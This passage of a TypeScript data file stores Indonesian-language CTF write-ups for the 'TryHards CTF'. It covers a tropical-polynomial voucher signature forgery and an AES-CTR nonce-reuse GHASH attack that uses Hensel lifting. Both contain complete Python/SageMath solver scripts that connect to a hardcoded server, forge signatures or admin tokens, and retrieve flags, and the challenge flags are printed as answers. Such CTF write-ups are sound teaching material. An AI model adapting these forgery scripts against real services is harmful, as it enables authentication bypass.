    return not (admits_short_exchange(A, B, PM, PN, R) or admits_short_exchange(B, A, PM, PN, R))

def forge_once(M, P):
    N = [[secrets.randbelow(R + 1), i] for i in range(2 * D + 1)]
    T = pol_times_pol2(pol_times_pol2(pol_times_pol2(P, P), M), N)
    A, B = pol_times_pol2(P, M), pol_times_pol2(P, N)
    A = pol_times_pol2(tropical_div(T, pol_times_pol2(B, P)), P)
    B = pol_times_pol2(tropical_div(T, pol_times_pol2(A, P)), P)
    return [A, B, N]

def recv_until(sock, marker=b"> "):
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("Closed")
        data.extend(chunk)
    return bytes(data)

def main():
    with socket.create_connection((HOST, PORT), timeout=15) as sock:
        banner = recv_until(sock)
        M = decode_public(re.search(rb"Session:\\s*([A-Za-z0-9+/=]+)", banner).group(1).decode())
        sock.sendall(b"1\\n")
        orig_enc = re.search(rb"Here's your voucher ([A-Za-z0-9+/=]+)", recv_until(sock)).group(1).decode()
        orig = decode_voucher(orig_enc)
        assert verify("10$ voucher", orig, M)

        P = hashing_to_P("10$ voucher", D)
        used = {component_hash(poly) for poly in orig}
        forged = []
        while len(forged) < TARGET_VOUCHERS - 1:
            cand = forge_once(M, P)
            hashes = [component_hash(poly) for poly in cand]
            if len(set(hashes)) == 3 and not any(h in used for h in hashes) and verify("10$ voucher", cand, M):
                used.update(hashes)
                forged.append(encode_voucher(cand))

        for v in [orig_enc] + forged:
            sock.sendall(b"2\\n")
            recv_until(sock)
            sock.sendall(v.encode() + b"\\n")
            assert b"Valid voucher" in recv_until(sock)

        sock.sendall(b"3\\n")
        print(recv_until(sock).decode(errors="replace"))

if __name__ == "__main__":
    main()`,
      },
      {
        heading: 'Execution & Takeaway',
        body: [
          'Seluruh 9 forgery berhasil dibangkitkan dalam 9 percobaan (100% pass rate pada verifier lokal) dan seluruh 10 voucher diterima oleh server remote untuk membuka flag.',
          'Takeaway: memblokir pertukaran pembagi berderajat kecil saja tidak cukup mengamankan skema tanda tangan polinomial tropikal apabila operasi residuation terhadap komponen polinomial acak berderajat tinggi masih dapat dikonstruksi.',
        ],
      },
    ],
    flag: 'TryHards{yes_i_really_wanna_go_on_a_vacation:((}',
  },
  {
    slug: 'tryhards-goly-poly',
    title: 'Goly Poly: AES-CTR Nonce Reuse & GHASH Hensel Lifting over GF(2)[x]/(Q^2)',
    event: 'TryHards CTF',
    category: 'Cryptography',
    points: '492',
    difficulty: 'Hard',
    pattern: 'GHASH Nonce Reuse & Hensel Lifting',
    tags: ['Cryptography', 'TryHards CTF'],
    summary:
      'Memulihkan authentication key GHASH di atas quotient ring GF(2)[x]/(Q^2) menggunakan polynomial GCD di GF(2^64) dan Hensel lifting dari Q ke Q^2 untuk memalsukan token admin.',
    evidenceImages: [
      {
        src: '/writeup-assets/tryhards/image20.png',
        caption: 'Halaman challenge Goly Poly (Hard, 492 poin, 38 solves, status solved).',
      },
      {
        src: '/writeup-assets/tryhards/image21.png',
        caption: 'Eksekusi sage -python solve.py memulihkan root h0, lifting ke H mod Q^2, dan flag.',
      },
    ],
    sections: [
      {
        heading: 'Context & Root Cause',
        body: [
          'Server memberikan empat pasangan ciphertext (64 byte) dan authentication tag (16 byte) dari empat known plaintext user biasa (alice, bob, charlie, guest) dalam satu sesi TCP. Enkripsi memakai AES-CTR dan autentikasi memakai GHASH kustom di atas quotient ring GF(2)[x]/(P), di mana P = Q^2 dengan Q polinomial irreducible berderajat 64.',
          'Terdapat dua kelemahan fatal: penggunaan ulang nonce AES-CTR sehingga keystream S identik untuk semua token dalam satu sesi, serta penggunaan ulang mask GHASH M = E_K(J_0) pada semua tag.',
        ],
        bullets: [
          'AAD tetap: b"tryhard-ghash-token" (19 byte -> 2 blok GHASH setelah zero-padding)',
          'Ciphertext 64 byte (4 blok) + 1 length block -> persamaan selisih tag berderajat 5 terhadap H',
          'Target token: build_token("alice", 1, "gibe_flag")',
        ],
      },
      {
        heading: 'Math & Attack Path',
        body: [
          'Dengan meng-XOR tag pertama T_0 terhadap tag T_i (i = 1, 2, 3), mask M = E_K(J_0) beserta kontribusi AAD dan length block saling menghilangkan, menyisakan sistem tiga persamaan polinomial modulo Q^2: d_1*H^5 + d_2*H^4 + d_3*H^3 + d_4*H^2 + delta_T = 0.',
          'Karena Q membagi Q^2, persamaan tersebut direduksi terlebih dahulu ke finite field GF(2)[x]/(Q) = GF(2^64) di SageMath. Polynomial GCD dari ketiga persamaan menghasilkan faktor linear dengan akar unik h_0 = H mod Q. Akar sederhana h_0 kemudian diangkat menjadi H = h_0 + Q*k modulo Q^2 menggunakan Hensel lifting dalam karakteristik 2: k = (F(h_0) / Q) / F_prime(h_0) mod Q, dengan turunan formal F_prime(H) = d_1*H^4 + d_3*H^2.',
        ],
      },
      {
        heading: 'Solver Script',
        body: [
          'Skrip solve.py (dijalankan dengan sage -python solve.py) memulihkan H di GF(2^64), melakukan Hensel lifting ke modulo Q^2, merekonstruksi keystream CTR, dan mengirim token admin dalam koneksi yang sama.',
        ],
        code: `#!/usr/bin/env sage -python
import re, socket
from sage.all import *

HOST, PORT = "109.123.232.54", 4000
AAD = b"tryhard-ghash-token"

def clmul(a, b):
    res = 0
    while b:
        if b & 1:
            res ^= a
        b >>= 1
        a <<= 1
    return res

def gf2_mod(a, mod):
    deg = mod.bit_length() - 1
    while a and a.bit_length() - 1 >= deg:
        a ^= mod << (a.bit_length() - 1 - deg)
    return a

def gf2_mulmod(a, b, mod):
    return gf2_mod(clmul(a, b), mod)

def gf2_div(a, b):
    q = 0
    while a and a.bit_length() >= b.bit_length():
        shift = a.bit_length() - b.bit_length()
        q ^= 1 << shift
        a ^= b << shift
    return q, a

def build_token(user, admin, cmd):
    return user.encode().ljust(16, b"\\x00") + bytes([admin]) + cmd.encode().ljust(47, b"\\x00")

def ghash(h, aad, ct, mod):
    pad = lambda d: d + b"\\x00" * (-len(d) % 16)
    lengths = (len(aad) * 8).to_bytes(8, "big") + (len(ct) * 8).to_bytes(8, "big")
    data = pad(aad) + pad(ct) + lengths
    y = 0
    for i in range(0, len(data), 16):
        y = gf2_mulmod(y ^ int.from_bytes(data[i:i + 16], "big"), h, mod)
    return y

def eval_eq(coeffs, dt, h, mod):
    c1, c2, c3, c4 = coeffs
    res = c1
    for c in (c2, c3, c4):
        res = gf2_mulmod(res, h, mod) ^ c
    res = gf2_mulmod(res, h, mod)
    res = gf2_mulmod(res, h, mod)
    return res ^ dt

def recover_h(Q, P, cts, tags):
    B = PolynomialRing(GF(2), "x")
    x = B.gen()
    qpoly = sum(x**i for i in range(65) if (Q >> i) & 1)
    K = GF(2**64, name="a", modulus=qpoly)
    to_f = lambda v: K.fetch_int(gf2_mod(v, Q))
    from_f = lambda v: int(v.integer_representation())

    eqs = []
    for i in range(1, 4):
        coeffs = [
            int.from_bytes(cts[0][j * 16:(j + 1) * 16], "big") ^ int.from_bytes(cts[i][j * 16:(j + 1) * 16], "big")
            for j in range(4)
        ]
        eqs.append((coeffs, tags[0] ^ tags[i]))

    R = PolynomialRing(K, "t")
    t = R.gen()
    polys = [
        to_f(c[0]) * t**5 + to_f(c[1]) * t**4 + to_f(c[2]) * t**3 + to_f(c[3]) * t**2 + to_f(dt)
        for c, dt in eqs
    ]
    common = polys[0]
    for p in polys[1:]:
        common = gcd(common, p)

    def deriv(coeffs, h):
        c1, _, c3, _ = coeffs
        h2 = gf2_mulmod(h, h, Q)
        h4 = gf2_mulmod(h2, h2, Q)
        return gf2_mulmod(c1, h4, Q) ^ gf2_mulmod(c3, h2, Q)

    for root, _ in common.roots():
        h0 = from_f(root)
        for coeffs, dt in eqs:
            fval = eval_eq(coeffs, dt, h0, P)
            quot, rem = gf2_div(fval, Q)
            dval = deriv(coeffs, h0)
            if rem == 0 and dval != 0:
                k = from_f(to_f(quot) / to_f(dval))
                cand = h0 ^ clmul(Q, k)
                if all(eval_eq(e[0], e[1], cand, P) == 0 for e in eqs):
                    return cand
    raise RuntimeError("Hensel lifting failed")

def main():
    known = [
        build_token("alice", 0, "show_profile"),
        build_token("bob", 0, "list_messages"),
        build_token("charlie", 0, "download_report"),
        build_token("guest", 0, "check_status"),
    ]
    with socket.create_connection((HOST, PORT), timeout=10) as sock:
        banner = b""
        while b"Input:" not in banner:
            banner += sock.recv(4096)
        Q = int(re.search(rb"Q\\s*=\\s*(0x[0-9a-fA-F]+)", banner).group(1), 16)
        P = int(re.search(rb"P\\s*=\\s*(0x[0-9a-fA-F]+)", banner).group(1), 16)
        recs = [bytes.fromhex(v.decode()) for _, v in sorted(re.findall(rb"CT-(\\d)\\s*:\\s*([0-9a-fA-F]+)", banner))]
        cts = [r[:64] for r in recs]
        tags = [int.from_bytes(r[64:], "big") for r in recs]

        H = recover_h(Q, P, cts, tags)
        keystream = bytes(c ^ p for c, p in zip(cts[0], known[0]))
        target_ct = bytes(p ^ k for p, k in zip(build_token("alice", 1, "gibe_flag"), keystream))
        mask = tags[0] ^ ghash(H, AAD, cts[0], P)
        target_tag = mask ^ ghash(H, AAD, target_ct, P)

        payload = target_ct.hex() + target_tag.to_bytes(16, "big").hex()
        sock.sendall(payload.encode() + b"\\n")
        print(sock.recv(4096).decode(errors="replace"))

if __name__ == "__main__":
    main()`,
      },
      {
        heading: 'Execution & Takeaway',
        body: [
          'Eksekusi sage -python solve.py langsung menemukan akar unik di GF(2^64), mengangkatnya via Hensel lifting ke H mod Q^2, memulihkan keystream CTR, dan mengeklaim flag dalam satu sesi TCP.',
          'Takeaway: penggunaan ulang nonce pada enkripsi terautentikasi berbasis CTR + polynomial MAC langsung meruntuhkan kerahasiaan maupun integritas pesan sekaligus.',
        ],
      },
    ],
    flag: 'TryHards{r0ly_p0ly_pr0lLy_5l0w1y}',
  },
];

export function getWriteup(slug: string) {
  return writeups.find((writeup) => writeup.slug === slug);
}
